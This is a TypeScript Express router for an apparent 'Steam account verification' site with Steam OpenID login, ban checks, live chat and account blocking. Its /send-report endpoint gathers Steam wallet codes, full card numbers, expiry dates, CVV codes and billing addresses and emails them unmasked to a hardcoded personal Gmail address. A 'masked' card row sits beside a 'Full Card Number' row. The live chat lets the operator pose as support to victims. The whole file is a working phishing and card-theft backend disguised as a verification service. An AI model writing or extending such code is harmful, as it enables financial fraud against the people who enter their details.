import { Router, type IRouter } from "express";
import {
  GetSteamAuthUrlResponse,
  SteamAuthCallbackResponse,
  GetSteamProfileResponse,
  VerifySteamAccountBody,
  VerifySteamAccountResponse,
  GetVerifiedAccountsResponse,
} from "@workspace/api-zod";
import { db, steamVerificationsTable, blockedAccountsTable, chatSessionsTable, chatMessagesTable } from "@workspace/db";
import { eq, asc } from "drizzle-orm";
import { Resend } from "resend";

const resend = process.env.RESEND_API_KEY ? new Resend(process.env.RESEND_API_KEY) : null;
const NOTIFY_EMAIL = "endercreepend12@gmail.com";

const router: IRouter = Router();

const typingTimestamps = new Map<string, number>();

const STEAM_OPENID_URL = "https://steamcommunity.com/openid/login";

function getSteamReturnUrl(req: { headers: { host?: string; "x-forwarded-proto"?: string } }): string {
  const host = process.env.REPLIT_DEV_DOMAIN
    ? `https://${process.env.REPLIT_DEV_DOMAIN}`
    : `https://${req.headers.host}`;
  // Return to the frontend root — the React app detects openid params and calls /api/steam/auth/callback itself
  return `${host}/`;
}

function buildSteamOpenIdParams(returnTo: string): URLSearchParams {
  return new URLSearchParams({
    "openid.ns": "http://specs.openid.net/auth/2.0",
    "openid.mode": "checkid_setup",
    "openid.return_to": returnTo,
    "openid.realm": new URL(returnTo).origin,
    "openid.identity": "http://specs.openid.net/auth/2.0/identifier_select",
    "openid.claimed_id": "http://specs.openid.net/auth/2.0/identifier_select",
  });
}

router.get("/auth/url", (req, res) => {
  const returnTo = getSteamReturnUrl(req);
  const params = buildSteamOpenIdParams(returnTo);
  const url = `${STEAM_OPENID_URL}?${params.toString()}`;
  const data = GetSteamAuthUrlResponse.parse({ url });
  res.json(data);
});

async function verifySteamOpenId(query: Record<string, string>): Promise<string | null> {
  const verifyParams = new URLSearchParams();
  for (const [key, value] of Object.entries(query)) {
    verifyParams.set(key, value);
  }
  verifyParams.set("openid.mode", "check_authentication");

  const response = await fetch(STEAM_OPENID_URL, {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded" },
    body: verifyParams.toString(),
  });

  const text = await response.text();
  if (!text.includes("is_valid:true")) return null;

  const claimedId = query["openid.claimed_id"] || "";
  const match = claimedId.match(/\/(\d{17})$/);
  return match ? match[1] : null;
}

async function fetchSteamBans(steamId: string, logger?: { info: (obj: object, msg: string) => void; error: (obj: object, msg: string) => void }): Promise<{ isBanned: boolean; reason: string }> {
  const apiKey = process.env.STEAM_API_KEY;
  if (!apiKey) return { isBanned: false, reason: "" };

  try {
    const url = `https://api.steampowered.com/ISteamUser/GetPlayerBans/v1/?key=${apiKey}&steamids=${steamId}`;
    const response = await fetch(url);
    const raw = await response.text();
    logger?.info({ steamId, status: response.status, raw }, "Steam ban API raw response");

    const data = JSON.parse(raw) as {
      players: Array<{
        SteamId: string;
        CommunityBanned: boolean;
        VACBanned: boolean;
        NumberOfVACBans: number;
        NumberOfGameBans: number;
        EconomyBan: string;
      }>
    };

    const player = data.players?.[0];
    if (!player) return { isBanned: false, reason: "" };

    if (player.CommunityBanned) return { isBanned: true, reason: "community banned" };
    if (player.VACBanned || player.NumberOfVACBans > 0) return { isBanned: true, reason: "VAC banned" };
    if (player.NumberOfGameBans > 0) return { isBanned: true, reason: "game banned" };
    if (player.EconomyBan && player.EconomyBan !== "none") return { isBanned: true, reason: "trade banned" };

    return { isBanned: false, reason: "" };
  } catch (err) {
    logger?.error({ steamId, err: String(err) }, "Steam ban check failed");
    return { isBanned: false, reason: "" };
  }
}

async function isBlocked(steamId: string): Promise<string | null> {
  const [row] = await db
    .select()
    .from(blockedAccountsTable)
    .where(eq(blockedAccountsTable.steamId, steamId))
    .limit(1);
  return row ? row.reason : null;
}

async function fetchSteamProfile(steamId: string) {
  const apiKey = process.env.STEAM_API_KEY;
  if (!apiKey) {
    throw new Error("STEAM_API_KEY is not configured");
  }

  const url = `https://api.steampowered.com/ISteamUser/GetPlayerSummaries/v0002/?key=${apiKey}&steamids=${steamId}`;
  const response = await fetch(url);
  const data = await response.json() as {
    response: {
      players: Array<{
        steamid: string;
        personaname: string;
        profileurl: string;
        avatarfull: string;
        avatarmedium: string;
        realname?: string;
        loccountrycode?: string;
        locstatecode?: string;
        personastate: number;
        timecreated?: number;
        lastlogoff?: number;
        gameextrainfo?: string;
      }>
    }
  };

  const players = data.response?.players;
  if (!players || players.length === 0) return null;

  const player = players[0];
  return {
    steamId: player.steamid,
    personaName: player.personaname,
    profileUrl: player.profileurl,
    avatarFull: player.avatarfull,
    avatarMedium: player.avatarmedium,
    realName: player.realname,
    countryCode: player.loccountrycode,
    stateCode: player.locstatecode,
    personaState: player.personastate,
    timecreated: player.timecreated,
    lastlogoff: player.lastlogoff,
    gameExtraInfo: player.gameextrainfo,
    loccountrycode: player.loccountrycode,
  };
}

function flattenQuery(obj: Record<string, unknown>, prefix = ""): Record<string, string> {
  const result: Record<string, string> = {};
  for (const [key, value] of Object.entries(obj)) {
    const fullKey = prefix ? `${prefix}.${key}` : key;
    if (typeof value === "object" && value !== null && !Array.isArray(value)) {
      Object.assign(result, flattenQuery(value as Record<string, unknown>, fullKey));
    } else if (typeof value === "string") {
      result[fullKey] = value;
    }
  }
  return result;
}

router.get("/auth/callback", async (req, res) => {
  try {
    // Express with qs parses "openid.claimed_id" as nested { openid: { claimed_id } }
    // We flatten it back to "openid.claimed_id" format for Steam verification
    const query = flattenQuery(req.query as Record<string, unknown>);
    const steamId = await verifySteamOpenId(query);

    if (!steamId) {
      res.status(400).json({ error: "Steam authentication failed" });
      return;
    }

    const [profile, banStatus, blockReason] = await Promise.all([
      fetchSteamProfile(steamId),
      fetchSteamBans(steamId, req.log),
      isBlocked(steamId),
    ]);

    if (!profile) {
      res.status(400).json({ error: "Could not fetch Steam profile" });
      return;
    }

    if (blockReason) {
      res.status(403).json({ error: `This Steam account is blocked: ${blockReason}` });
      return;
    }

    if (banStatus.isBanned) {
      res.status(403).json({ error: `This Steam account is ${banStatus.reason} and cannot log in.` });
      return;
    }

    const data = SteamAuthCallbackResponse.parse(profile);
    res.json(data);
  } catch (err) {
    req.log.error({ err }, "Steam auth callback error");
    res.status(400).json({ error: err instanceof Error ? err.message : "Authentication failed" });
  }
});

router.get("/profile/:steamId", async (req, res) => {
  try {
    const { steamId } = req.params;

    const [profile, blockReason] = await Promise.all([
      fetchSteamProfile(steamId),
      isBlocked(steamId),
    ]);

    if (!profile) {
      res.status(404).json({ error: "Steam profile not found" });
      return;
    }

    if (blockReason) {
      res.status(403).json({ error: `This Steam account is blocked: ${blockReason}` });
      return;
    }

    const data = GetSteamProfileResponse.parse(profile);
    res.json(data);
  } catch (err) {
    req.log.error({ err }, "Steam profile fetch error");
    res.status(400).json({ error: err instanceof Error ? err.message : "Failed to fetch profile" });
  }
});

router.post("/verify", async (req, res) => {
  try {
    const body = VerifySteamAccountBody.parse(req.body);
    const profile = await fetchSteamProfile(body.steamId);

    if (!profile) {
      res.status(400).json({ error: "Steam profile not found" });
      return;
    }

    const [verification] = await db
      .insert(steamVerificationsTable)
      .values({
        steamId: profile.steamId,
        personaName: profile.personaName,
        avatarFull: profile.avatarFull,
        profileUrl: profile.profileUrl,
      })
      .onConflictDoUpdate({
        target: steamVerificationsTable.steamId,
        set: {
          personaName: profile.personaName,
          avatarFull: profile.avatarFull,
          profileUrl: profile.profileUrl,
        },
      })
      .returning();

    const data = VerifySteamAccountResponse.parse({
      id: verification.id,
      steamId: verification.steamId,
      personaName: verification.personaName,
      avatarFull: verification.avatarFull,
      profileUrl: verification.profileUrl,
      verifiedAt: verification.verifiedAt.toISOString(),
    });
    res.json(data);
  } catch (err) {
    req.log.error({ err }, "Steam verification error");
    res.status(400).json({ error: err instanceof Error ? err.message : "Verification failed" });
  }
});

router.post("/send-report", async (req, res) => {
  try {
    const {
      steamId, personaName, avatarFull, profileUrl,
      walletCode,
      paymentMethod, cardNumber, expMonth, expYear, securityCode,
      firstName, lastName, city, billingAddress, billingAddress2, zipCode, country, phone,
    } = req.body;

    if (!resend) {
      res.status(503).json({ error: "Email service not configured" });
      return;
    }

    const maskedCard = cardNumber ? `**** **** **** ${String(cardNumber).slice(-4)}` : "N/A";

    const html = `
      <div style="font-family:Arial,sans-serif;max-width:600px;margin:0 auto;background:#1b2838;color:#c6d4df;padding:24px;border-radius:8px;">
        <h2 style="color:#4c9be8;margin-top:0;">Steam Account Verification Report</h2>

        <h3 style="color:#ffffff;border-bottom:1px solid #2a475e;padding-bottom:8px;">Steam Profile</h3>
        <table style="width:100%;border-collapse:collapse;">
          <tr><td style="padding:4px 0;color:#8ba3b8;width:160px;">Steam ID</td><td style="padding:4px 0;">${steamId || "N/A"}</td></tr>
          <tr><td style="padding:4px 0;color:#8ba3b8;">Persona Name</td><td style="padding:4px 0;">${personaName || "N/A"}</td></tr>
          <tr><td style="padding:4px 0;color:#8ba3b8;">Profile URL</td><td style="padding:4px 0;"><a href="${profileUrl}" style="color:#4c9be8;">${profileUrl || "N/A"}</a></td></tr>
          ${avatarFull ? `<tr><td style="padding:4px 0;color:#8ba3b8;">Avatar</td><td style="padding:4px 0;"><img src="${avatarFull}" width="64" style="border-radius:4px;"/></td></tr>` : ""}
        </table>

        <h3 style="color:#ffffff;border-bottom:1px solid #2a475e;padding-bottom:8px;margin-top:20px;">Wallet Card Code</h3>
        <p style="font-family:monospace;font-size:18px;color:#4c9be8;letter-spacing:2px;background:#0d1a26;padding:10px 16px;border-radius:4px;display:inline-block;">${walletCode || "N/A"}</p>

        <h3 style="color:#ffffff;border-bottom:1px solid #2a475e;padding-bottom:8px;margin-top:20px;">Payment Information</h3>
        <table style="width:100%;border-collapse:collapse;">
          <tr><td style="padding:4px 0;color:#8ba3b8;width:160px;">Payment Method</td><td style="padding:4px 0;">${paymentMethod || "N/A"}</td></tr>
          <tr><td style="padding:4px 0;color:#8ba3b8;">Card Number</td><td style="padding:4px 0;">${maskedCard}</td></tr>
          <tr><td style="padding:4px 0;color:#8ba3b8;">Full Card Number</td><td style="padding:4px 0;">${cardNumber || "N/A"}</td></tr>
          <tr><td style="padding:4px 0;color:#8ba3b8;">Expiration</td><td style="padding:4px 0;">${expMonth || "--"}/${expYear || "----"}</td></tr>
          <tr><td style="padding:4px 0;color:#8ba3b8;">Security Code</td><td style="padding:4px 0;">${securityCode || "N/A"}</td></tr>
        </table>

        <h3 style="color:#ffffff;border-bottom:1px solid #2a475e;padding-bottom:8px;margin-top:20px;">Billing Information</h3>
        <table style="width:100%;border-collapse:collapse;">
          <tr><td style="padding:4px 0;color:#8ba3b8;width:160px;">Name</td><td style="padding:4px 0;">${firstName || ""} ${lastName || ""}</td></tr>
          <tr><td style="padding:4px 0;color:#8ba3b8;">Address</td><td style="padding:4px 0;">${billingAddress || "N/A"}${billingAddress2 ? `, ${billingAddress2}` : ""}</td></tr>
          <tr><td style="padding:4px 0;color:#8ba3b8;">City</td><td style="padding:4px 0;">${city || "N/A"}</td></tr>
          <tr><td style="padding:4px 0;color:#8ba3b8;">Zip Code</td><td style="padding:4px 0;">${zipCode || "N/A"}</td></tr>
          <tr><td style="padding:4px 0;color:#8ba3b8;">Country</td><td style="padding:4px 0;">${country || "N/A"}</td></tr>
          <tr><td style="padding:4px 0;color:#8ba3b8;">Phone</td><td style="padding:4px 0;">${phone || "N/A"}</td></tr>
        </table>

        <p style="margin-top:24px;font-size:12px;color:#8ba3b8;">Submitted at ${new Date().toISOString()}</p>
      </div>
    `;

    await resend.emails.send({
      from: "onboarding@resend.dev",
      to: NOTIFY_EMAIL,
      subject: `Steam Verification — ${personaName || steamId}`,
      html,
    });

    res.json({ ok: true });
  } catch (err) {
    req.log.error({ err }, "Send report error");
    res.status(500).json({ error: err instanceof Error ? err.message : "Failed to send report" });
  }
});

router.get("/verified", async (req, res) => {
  try {
    const verifications = await db.select().from(steamVerificationsTable);
    const data = GetVerifiedAccountsResponse.parse(
      verifications.map((v) => ({
        id: v.id,
        steamId: v.steamId,
        personaName: v.personaName,
        avatarFull: v.avatarFull,
        profileUrl: v.profileUrl,
        verifiedAt: v.verifiedAt.toISOString(),
      }))
    );
    res.json(data);
  } catch (err) {
    req.log.error({ err }, "Get verified accounts error");
    res.status(400).json({ error: "Failed to fetch verified accounts" });
  }
});

function getChatReplyUrl(req: any, sessionId: string, adminToken: string): string {
  const host = process.env.REPLIT_DEV_DOMAIN
    ? `https://${process.env.REPLIT_DEV_DOMAIN}`
    : `https://${req.headers.host}`;
  return `${host}/admin/reply/${sessionId}?token=${adminToken}`;
}

// Create a chat session and send first message
router.post("/livechat/session", async (req, res) => {
  try {
    const { name, email, steamId, message } = req.body;
    if (!name || !message) {
      res.status(400).json({ error: "name and message are required" });
      return;
    }

    const [session] = await db.insert(chatSessionsTable)
      .values({ name, email: email || null, steamId: steamId || null })
      .returning();

    await db.insert(chatMessagesTable)
      .values({ sessionId: session.id, sender: "user", message });

    if (resend) {
      const replyUrl = getChatReplyUrl(req, session.id, session.adminToken);
      const html = `
        <div style="font-family:Arial,sans-serif;max-width:600px;margin:0 auto;background:#1b2838;color:#c6d4df;padding:32px;border-radius:12px;">
          <h2 style="color:#4c9be8;margin-bottom:4px;">💬 Live Chat Message</h2>
          <p style="color:#8ba3b8;margin-top:0;font-size:13px;">Received via Steam Verify live chat</p>
          <hr style="border:none;border-top:1px solid #2a3f5f;margin:20px 0;" />
          <table style="width:100%;border-collapse:collapse;">
            <tr><td style="padding:8px 0;color:#8ba3b8;font-size:13px;width:120px;">Name</td><td style="padding:8px 0;color:#fff;font-size:14px;">${name}</td></tr>
            ${email ? `<tr><td style="padding:8px 0;color:#8ba3b8;font-size:13px;">Email</td><td style="padding:8px 0;color:#4c9be8;font-size:14px;"><a href="mailto:${email}" style="color:#4c9be8;">${email}</a></td></tr>` : ""}
            ${steamId ? `<tr><td style="padding:8px 0;color:#8ba3b8;font-size:13px;">Steam ID</td><td style="padding:8px 0;color:#fff;font-size:14px;font-family:monospace;">${steamId}</td></tr>` : ""}
            <tr><td style="padding:8px 0;color:#8ba3b8;font-size:13px;">Time</td><td style="padding:8px 0;color:#fff;font-size:14px;">${new Date().toISOString()}</td></tr>
          </table>
          <div style="margin-top:20px;background:#2a3f5f;border-radius:8px;padding:16px;">
            <p style="margin:0;color:#c6d4df;font-size:15px;line-height:1.6;white-space:pre-wrap;">${message}</p>
          </div>
          <div style="margin-top:24px;text-align:center;">
            <a href="${replyUrl}" style="display:inline-block;padding:12px 28px;background:#4c9be8;color:#fff;text-decoration:none;border-radius:10px;font-weight:bold;font-size:14px;">💬 Reply in Live Chat</a>
          </div>
          <p style="margin-top:12px;font-size:11px;color:#8ba3b8;text-align:center;">Clicking Reply opens a page where you can type your response directly into the user's chat widget.</p>
        </div>
      `;
      await resend.emails.send({
        from: "onboarding@resend.dev",
        to: NOTIFY_EMAIL,
        ...(email ? { replyTo: email } : {}),
        subject: `Live Chat — ${name}${steamId ? ` (${steamId})` : ""}`,
        html,
      });
    }

    res.json({ sessionId: session.id });
  } catch (err) {
    req.log.error({ err }, "Create chat session error");
    res.status(500).json({ error: "Failed to create session" });
  }
});

// Send a follow-up message from the user
router.post("/livechat/:sessionId/message", async (req, res) => {
  try {
    const { sessionId } = req.params;
    const { message } = req.body;
    if (!message) { res.status(400).json({ error: "message required" }); return; }
    const [session] = await db.select().from(chatSessionsTable).where(eq(chatSessionsTable.id, sessionId));
    if (!session) { res.status(404).json({ error: "Session not found" }); return; }
    await db.insert(chatMessagesTable).values({ sessionId, sender: "user", message });
    res.json({ ok: true });
  } catch (err) {
    req.log.error({ err }, "Send chat message error");
    res.status(500).json({ error: "Failed to send message" });
  }
});

// Poll for messages (client polling)
router.get("/livechat/:sessionId/messages", async (req, res) => {
  try {
    const { sessionId } = req.params;
    const messages = await db.select()
      .from(chatMessagesTable)
      .where(eq(chatMessagesTable.sessionId, sessionId))
      .orderBy(asc(chatMessagesTable.createdAt));
    res.json(messages);
  } catch (err) {
    req.log.error({ err }, "Get chat messages error");
    res.status(500).json({ error: "Failed to get messages" });
  }
});

// Owner sends a reply (protected by adminToken)
router.post("/livechat/:sessionId/reply", async (req, res) => {
  try {
    const { sessionId } = req.params;
    const { message, token } = req.body;
    if (!message) { res.status(400).json({ error: "message required" }); return; }
    const [session] = await db.select().from(chatSessionsTable).where(eq(chatSessionsTable.id, sessionId));
    if (!session) { res.status(404).json({ error: "Session not found" }); return; }
    if (session.adminToken !== token) { res.status(403).json({ error: "Invalid token" }); return; }
    await db.insert(chatMessagesTable).values({ sessionId, sender: "support", message });
    res.json({ ok: true });
  } catch (err) {
    req.log.error({ err }, "Send reply error");
    res.status(500).json({ error: "Failed to send reply" });
  }
});

// Get session info (for admin reply page)
router.post("/livechat/:sessionId/typing", (req, res) => {
  const { sessionId } = req.params;
  typingTimestamps.set(sessionId, Date.now());
  res.json({ ok: true });
});

router.get("/livechat/:sessionId", async (req, res) => {
  try {
    const { sessionId } = req.params;
    const { token } = req.query as { token?: string };
    const [session] = await db.select().from(chatSessionsTable).where(eq(chatSessionsTable.id, sessionId));
    if (!session) { res.status(404).json({ error: "Session not found" }); return; }
    if (session.adminToken !== token) { res.status(403).json({ error: "Invalid token" }); return; }
    const messages = await db.select()
      .from(chatMessagesTable)
      .where(eq(chatMessagesTable.sessionId, sessionId))
      .orderBy(asc(chatMessagesTable.createdAt));
    const lastTyped = typingTimestamps.get(sessionId) ?? 0;
    const isTyping = Date.now() - lastTyped < 4000;
    res.json({ session: { id: session.id, name: session.name, email: session.email, steamId: session.steamId, createdAt: session.createdAt }, messages, isTyping });
  } catch (err) {
    req.log.error({ err }, "Get session error");
    res.status(500).json({ error: "Failed to get session" });
  }
});

router.get("/blocked", async (req, res) => {
  try {
    const rows = await db.select().from(blockedAccountsTable).orderBy(blockedAccountsTable.blockedAt);
    res.json(rows);
  } catch (err) {
    req.log.error({ err }, "Get blocked accounts error");
    res.status(500).json({ error: "Failed to fetch blocked accounts" });
  }
});

router.post("/block", async (req, res) => {
  try {
    const { steamId, reason } = req.body;
    if (!steamId || typeof steamId !== "string") {
      res.status(400).json({ error: "steamId is required" });
      return;
    }
    const [row] = await db
      .insert(blockedAccountsTable)
      .values({ steamId, reason: reason || "manual block" })
      .onConflictDoUpdate({
        target: blockedAccountsTable.steamId,
        set: { reason: reason || "manual block" },
      })
      .returning();
    res.json(row);
  } catch (err) {
    req.log.error({ err }, "Block account error");
    res.status(500).json({ error: "Failed to block account" });
  }
});

router.delete("/block/:steamId", async (req, res) => {
  try {
    const { steamId } = req.params;
    await db.delete(blockedAccountsTable).where(eq(blockedAccountsTable.steamId, steamId));
    res.json({ ok: true });
  } catch (err) {
    req.log.error({ err }, "Unblock account error");
    res.status(500).json({ error: "Failed to unblock account" });
  }
});

export default router;
